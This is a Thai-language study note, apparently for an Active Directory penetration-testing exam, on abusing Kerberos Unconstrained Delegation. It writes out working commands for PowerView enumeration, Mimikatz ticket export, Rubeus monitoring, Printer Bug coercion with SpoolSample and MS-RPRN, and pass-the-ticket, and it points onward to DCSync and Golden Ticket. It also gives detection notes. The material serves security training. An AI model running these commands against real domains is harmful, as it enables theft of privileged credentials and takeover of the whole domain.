## 🎯 อยู่ที่ขั้นตอนไหน (Attack Phase)

- **Privilege Escalation / Lateral Movement** — ใช้ตอนที่คุณยึดเครื่องที่มี Unconstrained Delegation ได้แล้ว แล้วรอ "เหยื่อใหญ่" เข้ามาต่อ
    
- เปรียบเทียบ: ลองนึกภาพ **"ล็อบบี้โรงแรม VIP"** ที่มีกฎพิเศษว่า — ใครก็ตามที่เดินเข้ามาแสดงบัตรผ่าน (ticket) ที่นี่ จะต้อง**ฝากสำเนาบัตรผ่านทั้งใบ**ไว้ที่แผนกต้อนรับ (ไม่ใช่แค่โชว์ให้ดู) เพื่อให้ล็อบบี้เอาไปใช้ติดต่อแผนกอื่นแทนตัวเอง (delegate) ได้
    
    ทีนี้ถ้าคุณยึดแผนกต้อนรับ (เครื่องที่ตั้งค่า Unconstrained Delegation) ได้ แล้วมี **Domain Admin เดินผ่านมาใช้บริการ** (login หรือ connect เข้ามา) — คุณจะได้สำเนาบัตรผ่านเต็มใบของ Domain Admin ไปเลย เอาไปปลอมตัวเป็นเขาที่ไหนก็ได้
    

## 🔑 เงื่อนไขที่ต้องมี (Prerequisites)

- [ ] สิทธิ์ที่ต้องมี: **Local Admin** บนเครื่องที่ตั้งค่า Unconstrained Delegation ไว้ (เพื่ออ่าน memory ของเครื่องได้)
- [ ] เครื่องมือที่ต้องมี: Mimikatz, Rubeus, PowerView (สำหรับหาเครื่องเป้าหมาย)
- [ ] เงื่อนไขพิเศษ: ต้องมี **เครื่อง/user ที่ทรงพลัง (เช่น Domain Admin หรือ DC)** เชื่อมต่อเข้ามาที่เครื่องนี้ในบางจังหวะ — ถ้าไม่มีใครเข้ามาเลย เทคนิคนี้ก็ทำอะไรไม่ได้

> 💡 **Unconstrained Delegation คืออะไร:** เป็น setting บน computer object ในโดเมนที่บอกว่า _"เครื่องนี้ได้รับอนุญาตให้เก็บ TGT ของทุกคนที่เข้ามาใช้บริการ แล้วเอาไปปลอมตัวเป็นเขาต่อกับเครื่องอื่นได้"_ — เดิมทีออกแบบมาเพื่อให้ระบบบางอย่าง (เช่น web server ที่ต้อง query database แทน user) ทำงานได้สะดวก แต่ถ้าตั้งค่าไว้แบบไม่ระวัง กลายเป็นช่องโหว่ใหญ่

## ⚔️ คำสั่งโจมตี (Attack Command)

**ขั้นที่ 1: หาเครื่องที่ตั้งค่า Unconstrained Delegation**

```powershell
Get-DomainComputer -Unconstrained
```

**ขั้นที่ 2: Monitor เครื่องนั้น รอดัก TGT ที่ลอยเข้ามา (Mimikatz)**

```powershell
mimikatz # privilege::debug
mimikatz # sekurlsa::tickets /export
```

```powershell
C:\Users\Public\Loader.exe -path http://127.0.0.1:8080/Rubeus.exe -args monitor /targetuser:DCORP-DC$ /interval:5 /nowrap
```

> คำสั่งนี้จะ export ตั๋วทั้งหมดที่อยู่ใน memory ของเครื่องนี้ ณ ขณะนั้น ออกมาเป็นไฟล์ `.kirbi`

**ขั้นที่ 3 (ทางลัด): บังคับให้ Domain Admin/DC เข้ามาเอง แทนที่จะรอเฉยๆ — Printer Bug**

```powershell
Rubeus.exe monitor /interval:5 /filteruser:DC01$
```

```powershell
C:\AD\Tools\MS-RPRN.exe \\dcorp-dc.dollarcorp.moneycorp.local \\dcorp-appsrv.dollarcorp.moneycorp.local
```

```powershell
# ใช้ SpoolSample บังคับ DC ให้ authenticate กลับมาที่เครื่องเรา
SpoolSample.exe DC01 ATTACKER-PC
```

> เปรียบเทียบ: แทนที่จะนั่งรอ VIP เดินผ่านล็อบบี้เฉยๆ (อาจรอเป็นวัน) เราใช้ "กลลวง" หลอกให้ DC (ซึ่งเปรียบเหมือนเจ้าหน้าที่ระดับสูงสุด) โทรกลับมาหาเราเอง โดยอ้างว่ามี print job รออยู่ — พอ DC โทรกลับมา ก็ทิ้ง TGT เต็มใบไว้ให้เราดักจับทันที

**ขั้นที่ 4: เอาตั๋วที่ดักได้มาใช้**

```powershell
mimikatz # kerberos::ptt [ticket_ที่ดักได้].kirbi
```

## ✅ ผลลัพธ์ที่ได้ (What You Get)

- **TGT เต็มใบของ Domain Controller หรือ Domain Admin** ที่หลงเข้ามาใช้บริการเครื่องนี้
- ถ้าดักได้ TGT ของ **DC เอง** (ผ่าน Printer Bug) → เอาไปทำ **DCSync** ต่อได้ทันที เพราะ DC มีสิทธิ์ replication อยู่แล้วโดย default

## ➡️ ขั้นต่อไป (Next Step / Attack Path)

- ดักได้ TGT ของ DC → **[[DCSync]]** ต่อ → ดึง krbtgt hash → **[[Golden Ticket]]**
- ดักได้ TGT ของ Domain Admin ตัวจริง → ใช้เข้าถึงทรัพยากรทั้งโดเมนได้ทันที ไม่ต้องผ่าน DCSync เลยด้วยซ้ำ

## 🛡️ ร่องรอยที่ทิ้งไว้ (Detection Notes)

- Printer Bug ทำให้เกิด **outbound authentication traffic ผิดปกติจาก DC** ไปยังเครื่องที่ไม่ควรจะติดต่อด้วย — Blue team เช็คได้จาก network log
- Event ID 4624 (Logon Type 3) จาก DC ไปยังเครื่องแปลกๆ เป็นสัญญาณเตือน

## 💡 จุดที่ต้องระวัง / คำถามที่ชอบออกสอบ

- **จุดสำคัญที่สุด:** Unconstrained Delegation เก็บ TGT ไว้ "แบบเต็มใบ" ต่างจาก **Constrained Delegation** ที่จำกัดว่าปลอมตัวได้แค่กับ service ที่ระบุไว้เท่านั้น (นี่คือเหตุผลที่มันอันตรายกว่ามาก และ Microsoft แนะนำให้เลิกใช้ Unconstrained ไปนานแล้ว)
- คำถามฮิต: "ทำไม Domain Controller ถึงมักตกเป็นเหยื่อของเทคนิคนี้เสมอ (ผ่าน Printer Bug)?" → เพราะ **DC ทุกตัว default จะมี Print Spooler service เปิดอยู่** และ DC เองก็มักถูกตั้งค่าให้ trust สำหรับ delegation โดยธรรมชาติของ role มันเอง
- ต้องแยกให้ออกจาก **[[Constrained Delegation]]** (ใช้ S4U2Self/S4U2Proxy แทน) และ [[Resource-Based Constrained Delegation (RBCD)]]** ซึ่งเป็นอีก 2 ท่าที่คล้ายกันแต่กลไกต่างกันโดยสิ้นเชิง — เหมาะเป็นหัวข้อถัดไป

---

